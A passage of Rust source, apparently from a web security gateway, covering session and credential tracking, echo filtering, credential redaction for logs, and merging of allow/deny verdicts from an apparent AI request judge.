        // the credential is remembered redacted. An origin keeps its request as it was: positions
        // are matched on it, and it is scrubbed where it is shown.
        let secret = observation
            .credential
            .map(|credential| credential_token(site, credential))
            .filter(|secret| !secret.is_empty());
        let shown_path = business_ai::display_path(Some(site), resolved.logical_path(), secret);
        // A sighting is displayed by this text, not by `request`: the session holds the credential
        // only as a digest, so once the credential is reissued under another one (an alias), a text
        // built from the raw path could no longer be scrubbed of it.
        let shown_request = format!("{} {shown_path}", observation.method);
        let request_id = request_number(observation.request_id);
        let mut claims = identity_claims(site.objects(), &request, &values);
        if site.authorization().is_some()
            && !claims.is_empty()
            && (observation.status == 206
                || summary.observed != Observed::Json
                || !xshield_core::context::authorization::Rule::valid_document(observation.body))
        {
            claims.clear();
        }
        let prepared_claims = SessionIdentity::prepare_claims(&self.key, &claims);
        // The organisation this response declares, if it does: a list it shows belongs to that
        // organisation even though the session takes the identity only after the values (docs/07
        // section 7.4.7). Otherwise the organisation the session already holds stamps the origin.
        let source = Source {
            request: &request,
            shown: (shown_request != request).then_some(shown_request.as_str()),
            request_id,
            at_ms: observation.now_ms,
            org: SessionIdentity::from_prepared(&prepared_claims).org_digest(),
        };
        let value_digests: Vec<Digest16> = values
            .iter()
            .map(|value| self.key.mac("value", value.value.as_bytes()))
            .collect();
        let request_credential = observation
            .credential
            .filter(|credential| !credential.is_empty());
        // Only after the strict learning gate: an issuing login belongs to
        // the new credential alone, never the submitted cookie or its address.
        let login = issued_id.filter(|_| {
            site.business_ai().is_some()
                && entry
                && observation.method == "POST"
                && observation.password
        });
        let active_credential = request_credential.filter(|_| success && login.is_none());
        // The session key of the request's credential, whatever the status: a redirect that reissues
        // a credential continues the session too (docs/01 section 1.2).
        let raw_id = request_credential.map(|credential| self.session_key(scope, credential));
        let credential_id = active_credential.and(raw_id);
        let credential_token_digest = active_credential.filter(|_| entry).map(|credential| {
            self.key
                .mac("value", credential_token(site, credential).as_bytes())
        });
        // The user this response declares, when it declares exactly one (B1), and the boundaries that
        // need no store: another subject (B2), a password login (B3), a logout (B4).
        let response_user = SessionIdentity::from_prepared(&prepared_claims).user_digest();
        let rotation = Rotation::of(
            site,
            request_credential,
            issued,
            observation.password,
            resolved.logical_path(),
        );
        let budget_key =
            request_credential.map(|credential| self.key.mac("session", credential.as_bytes()));
        let address_id = (success && entry && login.is_none() && !observation.client.is_empty())
            .then(|| {
                visitor.map_or_else(
                    || self.address_key(site.policy_scope(), observation.client),
                    |v| v.id,
                )
            });
        let shape_keys = shape.map(|shape| {
            let route = self.key.mac(
                "shape-route",
                format!(
                    "{}\0{} {}",
                    site.name(),
                    observation.method,
                    route_template(observation.path)
                )
                .as_bytes(),
            );
            let mut text = String::new();
            for field in &shape {
                text.push_str(&field.path);
                text.push('\0');
                text.push_str(&field.kind);
                text.push('\n');
            }
            let signature = self.key.mac("shape", text.as_bytes());
            (route, signature, shape)
        });
        let held_login =
            if success && entry && issued_id.is_none() && summary.observed == Observed::Json {
                let held: Vec<HeldValue> = values
                    .iter()
                    .zip(&value_digests)
                    .map(|(value, &digest)| HeldValue {
                        digest,
                        field: value.field.clone(),
                        at: value.at.clone(),
                        candidate: value.value.chars().count() >= LOGIN_CREDENTIAL_CHARS,
                    })
                    .collect();
                let long: Vec<Digest16> = credentials
                    .iter()
                    .map(|candidate| self.key.mac("value", candidate.value.as_bytes()))
                    .collect();
                if held.iter().any(|value| value.candidate) || !long.is_empty() {
                    let identity = SessionIdentity::from_prepared(&prepared_claims);
                    Some((held, long, identity))
                } else {
                    None
                }
            } else {
                None
            };
        let updates =
            authorization::Updates::prepare(site, observation, resolved, &values, &value_digests);
        let declared_user = prepared_claims
            .iter()
            .any(|claim| claim.role == IdentityRole::User);

        // Redirects and discarded replies have no body publication to
        // consume their request reservations.
        let finish_request = |session: &mut SessionContext| {
            business::cancel(session, observation.request_id);
            if let Some(rights) = &mut session.permissions {
                rights.finish_failed(observation.request_id);
            }
        };
        let accepts_response = |store: &mut ContextStore| {
            let now = observation.now_ms;
            let owner = raw_id.and_then(|id| store.owner_of(&id, now));
            if (site.strict_entries() && !entry && owner.is_none())
                || !Self::response_matches(store, site, owner, bound, request_id, now)
            {
                return false;
            }
            // Issuance can renew this login's own aliases, but a concurrent
            // login may already hold the key by the time the reply arrives.
            if site.business_ai().is_some()
                && issued_id
                    .and_then(|id| store.owner_of(&id, now))
                    .is_some_and(|id| Some(id) != bound)
            {
                if let Some(session) = bound.and_then(|id| store.existing(id, now)) {
                    finish_request(session);
                }
                return false;
            }
            true
        };
        let mut guard = site_entry.lock();
        // The synchronous API can renew an existing credential on a
        // non-entry. Only dispatched requests can publish business data.
        let direct_renewal = immediate && !entry && site.business_ai().is_some();
        if !direct_renewal && !accepts_response(&mut guard.store) {
            return summary;
        }
        if direct_renewal || renewal_only {
            let now = observation.now_ms;
            let before = guard.store.len();
            if let Some(id) = raw_id.and_then(|key| guard.store.owner_of(&key, now)) {
                if renewal_only && let Some(session) = guard.store.existing(id, now) {
                    finish_request(session);
                }
                if rotation.cut.is_none()
                    && let (Some(alias), Some(budget)) = (issued_id, budget_key)
                    && (guard.store.owner_of(&alias, now) == Some(id)
                        || rotation.may_continue(raw_id, issued_id)
                            && guard.store.add_alias(id, alias, budget, now))
                {
                    summary.issued_session = None;
                }
            }
            self.sync_store(before, &mut guard.store);
            return summary;
        }
        if self.total_sessions.load(Ordering::Acquire) + 2 > SESSIONS_MAX {
            let recognizes_credential =
                entry && (declared_user || !site.objects().declares_user_identity());
            let known_now = raw_id.and_then(|id| guard.store.owner_of(&id, observation.now_ms));
            // B1 below ends the session of a response that declares another user: the request's
            // credential and the issued one then need sessions of their own.
            let known_now = known_now.filter(|context| {
                !(success
                    && site.objects().declares_user_identity()
                    && response_user.is_some_and(|user| {
                        guard
                            .store
                            .user_of(context, observation.now_ms)
                            .is_some_and(|held| held != user)
                    }))
            });
            let mut will_have_seeded = false;
            let mut needed = 0usize;
            if credential_id.is_some() {
                if known_now.is_some() {
                    will_have_seeded = true;
                } else if recognizes_credential {
                    will_have_seeded = true;
                    needed += 1;
                }
            }
            if !will_have_seeded
                && let Some(addr) = address_id
                && !guard.store.contains(&addr, observation.now_ms)
            {
                needed += 1;
            }
            if let Some(id) = issued_id {
                // An issued credential that continues a session, or that another session or the
                // same one already holds, opens no session of its own.
                let owner = guard.store.owner_of(&id, observation.now_ms);
                let aliased = known_now.is_some()
                    && rotation.cut.is_none()
                    && rotation.may_continue(raw_id, issued_id);
                let opens = match owner {
                    None => !aliased && (!will_have_seeded || Some(id) != raw_id),
                    Some(owner) => owner != id && Some(owner) != known_now,
                };
                if opens {
                    needed += 1;
                }
            }
            if needed > 0 {
                guard = self.ensure_room_for(&site_entry, guard, needed, observation.now_ms);
                // Global eviction may release the site lock.
                if !accepts_response(&mut guard.store) {
                    return summary;
                }
            }
        }
        let before = guard.store.len();
        let mut known = raw_id.and_then(|id| guard.store.owner_of(&id, observation.now_ms));
        if !updates.identity.is_empty()
            && let Some(session) =
                known.and_then(|key| guard.store.existing(key, observation.now_ms))
            && !updates.current(session, request_id, observation.now_ms)
        {
            finish_request(session);
            self.sync_store(before, &mut guard.store);
            return summary;
        }
        if issuing_redirect
            && site.business_ai().is_some()
            && let Some(session) = bound.and_then(|id| guard.store.existing(id, observation.now_ms))
        {
            // Laravel and others set the cookie again on every answer, so the
            // address that the login was sent to is learned here as well.
            if let Some(evidence) = origin_evidence.as_ref().filter(|e| e.is_redirect()) {
                evidence.publish(session);
            }
            finish_request(session);
        }
        let mut fresh = None;
        if let Some(id) = login {
            // Reauthentication can reissue the same key or one of its
            // aliases. Retire the old login before publishing the response.
            if let Some(context) = known.take() {
                guard.store.remove_session(&context);
                fresh = Some(rotation.cut.unwrap_or(Fresh::Login));
            }
            guard.store.remove_session(&id);
        }
        // B1: a 2xx response that declares another user than the session's ends that session, with
        // every credential of it. The response is then judged for a credential no session holds.
        if success
            && site.objects().declares_user_identity()
            && let (Some(context), Some(user)) = (known, response_user)
            && guard
                .store
                .user_of(&context, observation.now_ms)
                .is_some_and(|held| held != user)
        {
            guard.store.remove_session(&context);
            known = None;
            fresh = Some(Fresh::Identity);
        }
        // The issued credential: a reissue that continues the session, or a session of its own.
        // `issued_learn` is the session the response is learned into for it.
        let mut issued_learn = issued_id;
        if let (Some(context), Some(id), Some(budget)) = (known, issued_id, budget_key)
            && rotation.may_continue(raw_id, issued_id)
        {
            let owner = guard.store.owner_of(&id, observation.now_ms);
            if let Some(cut) = rotation.cut {
                fresh = Some(cut);
            } else if owner == Some(context) && id != context {
                issued_learn = None;
            } else if owner.is_none() {
                if guard
                    .store
                    .add_alias(context, id, budget, observation.now_ms)
                {
                    issued_learn = None;
                }
            } else if guard
                .store
                .take_alias_from_other(&id, context, observation.now_ms)
            {
                fresh = Some(Fresh::Shared);
            }
        } else if let (Some(context), Some(id)) = (known, issued_id)
            && raw_id == issued_id
            && id != context
            && rotation.cut.is_none()
            && guard.store.owner_of(&id, observation.now_ms) == Some(context)
        {
            // The origin sets the credential the request carried again, and it is already another
            // key of the session (a sliding cookie): learning into it by its own id would take it
            // out of the alias table and open an empty context under it.
            issued_learn = None;
        }
        // The origin recognizes the request's credential (docs/01 section 1.2) when it answers an entry
        // with 2xx and the site has no user identity position, or, with one, when the response declares a
        // user that survived echo filtering. A credential that is another key of a session is
        // recognized already.
        if known.is_none()
            && let (Some(id), Some(token)) = (credential_id, credential_token_digest)
            && (declared_user || !site.objects().declares_user_identity())
        {
            guard
                .store
                .start_session(scope, id, origin, token, observation.now_ms);
        }
        // Only a credential that has a live session, one the origin answered earlier or one just recognized,
        // learns from this response (docs/01 section 1.2). Any other is judged as no credential.
        // The context that held the credential before this response is also the one it learns into
        // when the reissue above pushed the credential out as the oldest alias of a full context.
        let seeded_id = credential_id
            .and_then(|id| guard.store.owner_of(&id, observation.now_ms))
            .or(credential_id.and(known));
        if let Some((route, signature, shape)) = shape_keys {
            summary.shape = insert_shape_if_new(&mut guard.shapes, route, signature, shape);
        }
        if let Some(evidence) = &mut origin_evidence {
            evidence.distrust(&guard.business);
            guard.business.names.learn(evidence.names());
            guard.business.kinds.learn(evidence.kinds());
            guard.business.columns.learn(evidence.numbers());
            let request = crate::context::request_number(observation.request_id);
            if let Some(asked) = guard.business.envelopes.answered(request) {
                guard.business.envelopes.learn(
                    &self.key,
                    asked,
                    observation.status,
                    observation.content_type,
                    observation.delivery,
                    observation.body,
                );
            }
        }
        // A JSON login answered to a client with no credential is held until the credential it
        // issues starts a session (docs/01 section 1.7). Values the request sent are left out, as
        // an echo teaches nothing. Only a login with a candidate credential is worth holding. A
        // long candidate is a credential too, but no value: it is held by its keyed hash only.
        if seeded_id.is_none()
            && let Some((held, long, identity)) = held_login
        {
            summary.pending_values = Some(held.len() + long.len());
            guard.store.hold_login_with_evidence(
                scope,
                request_id,
                observation.now_ms,
                (held, long, identity),
                origin_evidence.take(),
            );
        }
        // The new-value count is the one of the first context the response
        // reaches: the address (a sign-up page) or the session.
        let mut new_values = None;
        if seeded_id.is_none()
            && let Some(addr) = address_id
            // Only a new visitor can establish a context. A delayed page
            // response cannot restore a visitor retired by login or eviction.
            && visitor.is_none_or(|v| v.minted || guard.store.contains(&addr, observation.now_ms))
        {
            // A sign-up page shows a new user's id to a client that has no
            // session yet; the next sign-up request is judged against that.
            let anonymous = guard.store.session(addr, origin, observation.now_ms);
            new_values = Some(anonymous.remember_digests(&source, &values, &value_digests));
            if visitor.is_some() {
                summary.entry_passed =
                    anonymous.pass_entry(&shown_path, observation.now_ms, request_id);
                anonymous.record_request(Recent {
                    method: observation.method.to_owned(),
                    path: shown_path.clone().into_owned(),
                    status: observation.status,
                    request_id,
                    at_ms: observation.now_ms,
                });
            }
        }
        let mut exposure_users: Vec<Option<Digest16>> = Vec::with_capacity(2);
        for id in [seeded_id, issued_learn.filter(|id| Some(*id) != seeded_id)]
            .into_iter()
            .flatten()
        {
            // A Set-Cookie or a matching path is insufficient. Record an
            // originating POST only at insertion of a new context, after all
            // response gates, under the same site lock. Alias renewal does
            // not reach this branch as a newly issued owner.
            let created = entry
                && observation.method == "POST"
                && site.business_ai().is_some()
                && issued_learn == Some(id)
                && !guard.store.contains(&id, observation.now_ms);
            let session = guard.store.session(id, origin, observation.now_ms);
            if created {
                session.context_start = Some(request_id);
            }
            let added = session.remember_digests(&source, &values, &value_digests);
            let changed = if site.authorization().is_some() {
                session.refresh_identity(&prepared_claims, &updates.identity)
            } else {
                session.declare_identity_prepared(&prepared_claims);
                false
            };
            updates.publish(session, site, observation, changed, known == Some(id));
            if let Some(evidence) = &origin_evidence {
                evidence.publish(session);
            }
            exposure_users.push(session.identity().user_digest());
            if new_values.is_none() {
                new_values = Some(added);
            }
            session.record_request(Recent {
                method: observation.method.to_owned(),
                path: shown_path.clone().into_owned(),
                status: observation.status,
                request_id,
                at_ms: observation.now_ms,
            });
            // The entries a session passed are only shown, so the path is kept as it may be shown.
            if entry && session.pass_entry(&shown_path, observation.now_ms, request_id) {
                summary.entry_passed = true;
            }
        }
        self.sync_store(before, &mut guard.store);
        drop(guard);
        summary.fresh = fresh;
        if issued_learn.is_none() {
            // The credential continued a session: no session was issued.
            summary.issued_session = None;
        }

        for user_digest in exposure_users {
            summary.exposure = exposure::exposure(
                site.objects(),
                observation.method,
                resolved.logical_path(),
                &as_sent,
                |value| SessionIdentity::is_other_user_digest(user_digest, &self.key, value),
            );
            if summary.exposure.is_some() {
                break;
            }
        }
        summary.new_values = new_values.unwrap_or(0);
        summary
    }

    /// Counts a response's values and fingerprints them into its summary. This is done before the
    /// echo of the request is dropped, so the counts describe the response as the origin sent it.
    fn count_values(
        &self,
        site: &SiteSpec,
        observation: &Observation<'_>,
        resolved: &Resolved,
        values: &[ResponseValue],
        summary: &mut ObservationSummary,
    ) {
        summary.values = values.len();
        summary.fields = field_counts(values);
        summary.fingerprints = fingerprints(&self.key, site, observation, resolved, values);
    }

    /// The digests of every token of a request's path, query and body, for a
    /// request whose values were not all extracted: an echo of any token is then
    /// not learned either. Each token is taken from the text as sent and as the
    /// origin may decode it: percent escapes in the path, query and body, and
    /// JSON `\uXXXX` escapes in the body. `None` when the distinct tokens exceed
    /// [`TOKENS_MAX`].
    fn token_digests(&self, request: &RequestFacts<'_>) -> Option<Vec<Digest16>> {
        let query = request.query.unwrap_or("");
        let body = String::from_utf8_lossy(request.body);
        let texts = [
            request.path.to_owned(),
            percent_decode(request.path, false),
            query.to_owned(),
            percent_decode(query, true),
            body.to_string(),
            percent_decode(&body, false),
            json_unescape(&body),
        ];
        let mut digests = HashSet::new();
        for text in &texts {
            for token in value_tokens(text) {
                digests.insert(self.key.mac("value", token.as_bytes()));
                if digests.len() > TOKENS_MAX {
                    return None;
                }
            }
        }
        Some(digests.into_iter().collect())
    }

    /// Extracts the configured credential from `cookie_header` / header values.
    #[must_use]
    pub fn credential_from<'a>(
        site: &SiteSpec,
        cookie_header: Option<&'a str>,
        named_header: Option<&'a str>,
    ) -> Option<&'a str> {
        match site.session() {
            SessionCredential::Header(_) => named_header.filter(|value| !value.is_empty()),
            SessionCredential::Cookie(name) => cookie_header.and_then(|cookies| {
                cookies.split(';').find_map(|pair| {
                    let (key, value) = pair.trim().split_once('=')?;
                    (key == name && !value.is_empty()).then_some(value)
                })
            }),
        }
    }

    /// Number of sessions currently held.
    #[must_use]
    pub fn session_count(&self) -> usize {
        self.total_sessions.load(Ordering::Acquire)
    }
}

struct RankedOrigins {
    objects: Vec<Option<String>>,
    tiers: Vec<Option<(Tier, Reliability)>>,
}

/// Looks up the object class and tier for each ranked origin of a request value.
fn ranked_origins(objects: &ObjectMap, ranked: &[&Origin]) -> RankedOrigins {
    RankedOrigins {
        objects: ranked
            .iter()
            .map(|origin| origin_object(objects, origin).map(str::to_owned))
            .collect(),
        tiers: ranked
            .iter()
            .map(|origin| origin_tier(objects, origin))
            .collect(),
    }
}

/// Filters echoed request values out of one response's extracted scalars before learning,
/// login holding, identity declaration, or address context recording (docs/01 section 1.2).
struct EchoFilter<'a> {
    key: &'a ContextKey,
    request: &'a str,
    observed: Observed,
    rules: Rules,
    sent: HashSet<Digest16>,
    typed: HashSet<Digest16>,
    echo: HashSet<Digest16>,
}

impl<'a> EchoFilter<'a> {
    fn new(
        key: &'a ContextKey,
        request: &'a str,
        observed: Observed,
        site: &SiteSpec,
        observation: &Observation<'_>,
    ) -> Self {
        Self {
            key,
            request,
            observed,
            rules: Rules::of(site.advanced()),
            sent: observation.sent.iter().copied().collect(),
            typed: observation.typed.iter().copied().collect(),
            echo: observation.echo.iter().copied().collect(),
        }
    }

    fn keep(&self, value: &ResponseValue) -> bool {
        let digest = self.key.mac("value", value.value.as_bytes());
        if self.echo.contains(&digest) || self.sent_hit(digest, &value.value) {
            return false;
        }
        if self.typed.contains(&digest) {
            if self.observed != Observed::Json {
                return false;
            }
            let last = value.field.rsplit('.').next().unwrap_or(&value.field);
            return is_id_like(last)
                || declares(
                    Shown {
                        field: &value.field,
                        request: self.request,
                    },
                    &self.rules,
                );
        }
        true
    }

    /// A value hits `sent` when its whole digest is in `sent`, or when tokenizing it with
    /// [`value_tokens`] yields at least one token and every token's digest is in `sent`.
    fn sent_hit(&self, digest: Digest16, text: &str) -> bool {
        if self.sent.is_empty() {
            return false;
        }
        if self.sent.contains(&digest) {
            return true;
        }
        let mut any = false;
        for token in value_tokens(text) {
            any = true;
            if !self.sent.contains(&self.key.mac("value", token.as_bytes())) {
                return false;
            }
        }
        any
    }
}

/// Splits `text` on anything outside `[A-Za-z0-9-_.@+]`, shared between truncated request token
/// collection and response echo matching.
fn value_tokens(text: &str) -> impl Iterator<Item = &str> {
    text.split(|c: char| !(c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | '@' | '+')))
        .filter(|token| !token.is_empty())
}

/// The route resolution of an observed response: the one the edge computed, or the
/// plain one when no route covers its request.
fn routed_observation<'a>(observation: &Observation<'a>) -> Cow<'a, Resolved> {
    observation.route.map_or_else(
        || Cow::Owned(Resolved::plain(observation.path)),
        Cow::Borrowed,
    )
}

/// The request's route resolution: the one the edge computed, or the plain one
/// when no route covers the request.
fn resolved_of<'a>(request: &RequestFacts<'a>) -> Cow<'a, Resolved> {
    request
        .route
        .map_or_else(|| Cow::Owned(Resolved::plain(request.path)), Cow::Borrowed)
}

/// The text a login response must carry to be this credential (docs/01 section 1.7). Only the
/// `Authorization` header carries an authentication scheme in HTTP, so only its value is cut
/// down to the token. Any other header, and a cookie, is the credential as it is: a custom header
/// may hold a raw value with a space in it, and that value is not a scheme.
fn credential_token<'a>(site: &SiteSpec, credential: &'a str) -> &'a str {
    match site.session() {
        SessionCredential::Header(name) if name.eq_ignore_ascii_case("authorization") => {
            without_scheme(credential)
        }
        SessionCredential::Header(_) | SessionCredential::Cookie(_) => credential,
    }
}

/// The text that must never reach Jev or the log for this request: the session credential, and for
/// an `Authorization` header its token without the scheme. A client that repeats its bearer token
/// in the query, the body or the path sends the bare token, never `Bearer <token>`, and the bare
/// token is part of the full header value, so matching on it covers both.
fn redaction_secret<'a>(site: Option<&SiteSpec>, request: &RequestFacts<'a>) -> Option<&'a str> {
    let credential = request.credential?;
    let secret = site.map_or(credential, |site| credential_token(site, credential));
    (!secret.is_empty()).then_some(secret)
}

/// What decides, without the store, whether a credential a response issues continues the session of
/// the credential the request carried (docs/01 section 1.2).
struct Rotation {
    /// The boundary the pair of credentials and the request already cross: another subject, a
    /// password login, a logout. `None` when none is.
    cut: Option<Fresh>,
    /// The issued credential is long enough to be a session key, and differs from the request's.
    long_enough: bool,
}

impl Rotation {
    fn of(
        site: &SiteSpec,
        request: Option<&str>,
        issued: Option<&str>,
        password: bool,
        path: &str,
    ) -> Self {
        let (Some(request), Some(issued)) = (request, issued) else {
            return Self {
                cut: None,
                long_enough: false,
            };
        };
        let old = credential_token(site, request);
        let new = credential_token(site, issued);
        let cut = if subject::differs(old, new) {
            Some(Fresh::Subject)
        } else if password {
            Some(Fresh::Login)
        } else if is_logout_path(path) {
            Some(Fresh::Logout)
        } else {
            None
        };
        Self {
            cut,
            long_enough: request != issued && new.chars().count() >= LOGIN_CREDENTIAL_CHARS,
        }
    }

    /// Whether the issued credential may be taken for another key of the request's session: it is
    /// a different, long credential. The boundaries decide what happens to it after that.
    fn may_continue(&self, request: Option<Digest16>, issued: Option<Digest16>) -> bool {
        self.long_enough && request.is_some() && issued.is_some() && request != issued
    }
}

/// Whether the request carried a password field, or may have: a value whose field name or position
/// names one, or values that were not all read (docs/01 section 1.2).
fn carries_password(extracted: &ExtractedRequest) -> bool {
    extracted.truncated
        || extracted.values.iter().any(|value| {
            let named = |text: &str| {
                let lower = text.to_ascii_lowercase();
                ["password", "passwd", "pwd"]
                    .iter()
                    .any(|word| lower.contains(word))
            };
            crate::state::pass_field(&value.at)
                || named(&value.at)
                || value
                    .key
                    .as_deref()
                    .is_some_and(|key| crate::state::pass_field(key) || named(key))
        })
}

/// Whether `path` ends in a word for renewing a token, as in `/auth/refresh` or `/oauth/token`.
#[must_use]
pub fn renews_token(path: &str) -> bool {
    let word = path.trim_end_matches('/').rsplit('/').next();
    let word = word.unwrap_or_default().to_ascii_lowercase();
    matches!(
        word.replace(['-', '_'], "").as_str(),
        "token" | "refresh" | "refreshtoken" | "renew" | "renewtoken" | "tokenrefresh"
    )
}

/// Whether `path` ends in a logout: its last non-empty segment, cut at the first dot and without
/// `-` and `_`, is `logout`, `signout`, `logoff` or `signoff` in any case (docs/01 section 1.2).
#[must_use]
pub fn is_logout_path(path: &str) -> bool {
    let Some(segment) = path.rsplit('/').find(|segment| !segment.is_empty()) else {
        return false;
    };
    let name = segment.split('.').next().unwrap_or("");
    let name: String = name
        .chars()
        .filter(|ch| *ch != '-' && *ch != '_')
        .map(|ch| ch.to_ascii_lowercase())
        .collect();
    matches!(name.as_str(), "logout" | "signout" | "logoff" | "signoff")
}

/// `value` without a leading authentication scheme, such as `Bearer `. A scheme is a token
/// (RFC 9110 section 11.1), so digits and some symbols may be in it.
fn without_scheme(value: &str) -> &str {
    match value.split_once(' ') {
        Some((scheme, rest)) if !scheme.is_empty() && scheme.bytes().all(is_token_char) => {
            rest.trim_start()
        }
        _ => value,
    }
}

/// A character of an HTTP token (RFC 9110 section 5.6.2).
fn is_token_char(byte: u8) -> bool {
    byte.is_ascii_alphanumeric()
        || matches!(
            byte,
            b'!' | b'#'
                | b'$'
                | b'%'
                | b'&'
                | b'\''
                | b'*'
                | b'+'
                | b'-'
                | b'.'
                | b'^'
                | b'_'
                | b'`'
                | b'|'
                | b'~'
        )
}

/// Takes out of the request's values the ones that are the interface name (they
/// are the name now, not values to verify), and marks the URL path segments a
/// route fixes as inert: they are configuration.
fn settle_values(extracted: &mut ExtractedRequest, resolved: &Resolved) {
    extracted
        .values
        .retain(|value| !resolved.name_locations().contains(&value.at));
    for value in &mut extracted.values {
        let fixed = value
            .at
            .strip_prefix("path[")
            .and_then(|rest| rest.strip_suffix(']'))
            .and_then(|index| index.parse::<usize>().ok())
            .is_some_and(|index| index < resolved.fixed_segments());
        if fixed {
            value.inert = true;
        }
    }
}

/// Formats `seen_as` labels for each ranked origin in order.
fn seen_as_texts(
    ranked: &[&Origin],
    origin_objects: &[Option<String>],
    origin_tiers: &[Option<(Tier, Reliability)>],
) -> Vec<String> {
    ranked
        .iter()
        .zip(origin_objects)
        .zip(origin_tiers)
        .map(|((origin, object), tier)| seen_text(origin, object.as_deref(), *tier))
        .collect()
}

/// What `seen_as` says of one origin: `field @ request`, then the kind of object its response
/// position carries, then, where the map gives the position a tier, the tier and how sure the
/// map is of it. A site without tiers reads exactly as it did before tiers.
fn seen_text(origin: &Origin, object: Option<&str>, tier: Option<(Tier, Reliability)>) -> String {
    let base = match object {
        Some(kind) => format!("{} @ {} [{kind}]", origin.field, origin.shown_request()),
        None => format!("{} @ {}", origin.field, origin.shown_request()),
    };
    match tier {
        Some((tier, reliability)) => format!(
            "{base} (tier {}, reliability {})",
            tier_name(tier),
            reliability_name(reliability)
        ),
        None => base,
    }
}

/// The row before judging: the request as the gateway read it. `judge` settles
/// the decision fields before the row is returned.
fn base_row(
    site: Option<&SiteSpec>,
    request: &RequestFacts<'_>,
    resolved: &Resolved,
) -> DecisionRecord {
    let secret_words = site.map_or(&[][..], |site| site.advanced().secret_fields());
    let secret = redaction_secret(site, request);
    DecisionRecord {
        at_millis: request.now_ms,
        request_id: request.request_id.to_owned(),
        site: site.map(|site| site.name().to_owned()),
        site_version: None,
        edge: String::new(),
        host: String::new(),
        client: request.client.to_owned(),
        session: String::new(),
        context: None,
        method: request.method.to_owned(),
        path: business_ai::display_path(site, request.path, secret).into_owned(),
        logical_path: business_ai::display_path(site, resolved.logical_path(), secret).into_owned(),
        api: resolved.api().cloned(),
        request_headers: request.request_headers.to_vec(),
        query: request
            .query
            .filter(|_| site.and_then(SiteSpec::business_ai).is_none())
            .map(|query| redacted_query(query, secret, secret_words)),
        status: None,
        decision_path: DecisionPath::NoSession,
        outcome: Outcome::Blocked,
        trace: Trace::new(),
        jev: None,
    }
}

/// The response summary of a request the gateway did not forward.
fn not_forwarded() -> ObservationSummary {
    let mut summary = ObservationSummary::new(None, 0, Observed::Skipped);
    summary.skip = Some(Skip::NotForwarded);
    summary
}

/// The row for a request the gateway refuses before synchronous judging
/// and nothing learned: no admission (503), no site owns its host (404), or its
/// body is over the read limit on a site that rejects those
/// (`body_not_inspectable`, 413). Both are refusals
/// that happen whatever the site's mode (docs/07 section 7.4.1).
#[must_use]
pub fn refused_row(
    site: Option<&SiteSpec>,
    request: &RequestFacts<'_>,
    decision_path: DecisionPath,
    status: u16,
) -> DecisionRecord {
    let routed = resolved_of(request);
    let mut record = base_row(site, request, &routed);
    record.decision_path = decision_path;
    record.outcome = Outcome::Blocked;
    record.status = Some(status);
    record.trace.refused = Some(
        match decision_path {
            DecisionPath::UnknownSite => "unknown_site",
            DecisionPath::JevUnavailable => "judging_unavailable",
            _ => "body_not_inspectable",
        }
        .to_owned(),
    );
    record.trace.response = Some(not_forwarded());
    record
}

fn unjudged(mut row: JevRecord, code: &str) -> (Verdict, JevRecord) {
    row.failure = Some(code.to_owned());
    (Verdict::Unjudged(DecisionPath::JevUnavailable), row)
}

/// How one batch's call ended, for the merge in [`Judge::call_batches`].
#[derive(Clone, Copy, PartialEq, Eq)]
enum Kind {
    /// Jev allowed the batch: `access` is ALLOW and `attack` is BENIGN.
    Allow,
    /// Jev denied the batch: `access` is DENY or `attack` is ATTACK.
    Deny,
    /// The top option of a question is UNKNOWN, or two options tie.
    Unknown,
    /// No usable answer: a timeout, a transport or HTTP failure, or an invalid reply.
    Failed,
}

/// What one batch's call came to: the batch's place in the request, how the call ended, and the
/// record of the call.
struct BatchAnswer {
    info: ReplyInfo,
    index: usize,
    kind: Kind,
    row: JevRecord,
}

impl BatchAnswer {
    /// The weaker of the two probabilities an allow rests on: `min(P(ALLOW), P(BENIGN))`.
    fn assurance(&self) -> f64 {
        let access = self.row.access.get("ALLOW").copied().unwrap_or(0.0);
        let attack = self.row.attack.get("BENIGN").copied().unwrap_or(0.0);
        access.min(attack)
    }
}

/// The position in `answers` of the batch whose answer decides the request (docs/02 section 2.5).
/// A denial decides first, then a failure, then an UNKNOWN; among several of one kind the lowest
/// batch wins. When every batch allows, the least assured one decides, the lowest batch on a tie.
fn decisive(answers: &[BatchAnswer]) -> Option<usize> {
    let first = |kind: Kind| {
        answers
            .iter()
            .enumerate()
            .filter(|(_, answer)| answer.kind == kind)
            .min_by_key(|(_, answer)| answer.index)
            .map(|(position, _)| position)
    };
    first(Kind::Deny)
        .or_else(|| first(Kind::Failed))
        .or_else(|| first(Kind::Unknown))
        .or_else(|| {
            answers
                .iter()
                .enumerate()
                .filter(|(_, answer)| answer.kind == Kind::Allow)
                .min_by(|(_, left), (_, right)| {
                    left.assurance()
                        .total_cmp(&right.assurance())
                        .then(left.index.cmp(&right.index))
                })
                .map(|(position, _)| position)
        })
}

/// The usage of several calls: each top-level number is added up by name, and every other field
/// is the one the decisive batch reports (docs/02 section 2.5).
fn merged_usage(answers: &[BatchAnswer], decisive: usize) -> Option<serde_json::Value> {
    let shown = answers.get(decisive)?.row.usage.as_ref()?.as_object()?;
    let mut merged = serde_json::Map::new();
    for usage in answers
        .iter()
        .filter_map(|answer| answer.row.usage.as_ref()?.as_object())
    {
        for (name, amount) in usage {
            let Some(number) = amount.as_number() else {
                continue;
            };
            let total = match merged.get(name).and_then(serde_json::Value::as_number) {
                Some(sum) => add_numbers(sum, number),
                None => number.clone(),
            };
            merged.insert(name.clone(), serde_json::Value::Number(total));
        }
    }
    for (name, value) in shown {
        if !value.is_number() {
            merged.insert(name.clone(), value.clone());
        }
    }
    Some(serde_json::Value::Object(merged))
}

/// The sum of two JSON numbers: exact for whole numbers, floating point otherwise.
fn add_numbers(left: &serde_json::Number, right: &serde_json::Number) -> serde_json::Number {
    if let (Some(a), Some(b)) = (left.as_u64(), right.as_u64()) {
        return serde_json::Number::from(a.saturating_add(b));
    }
    let sum = left.as_f64().unwrap_or(0.0) + right.as_f64().unwrap_or(0.0);
    serde_json::Number::from_f64(sum).unwrap_or_else(|| left.clone())
}

/// The status and the start of the reply a refused call got back, if any.
fn failure_reply(failure: &JevFailure) -> Option<(u16, &[u8])> {
    match failure {
        JevFailure::RateLimited { body } => Some((429, body.as_slice())),
        JevFailure::Http { status, body } => Some((*status, body.as_slice())),
        _ => None,
    }
}

/// The first [`REPLY_BYTES_MAX`] bytes of a reply, decoded leniently.
fn lenient_text(bytes: &[u8]) -> String {
    String::from_utf8_lossy(&bytes[..bytes.len().min(REPLY_BYTES_MAX)]).into_owned()
}

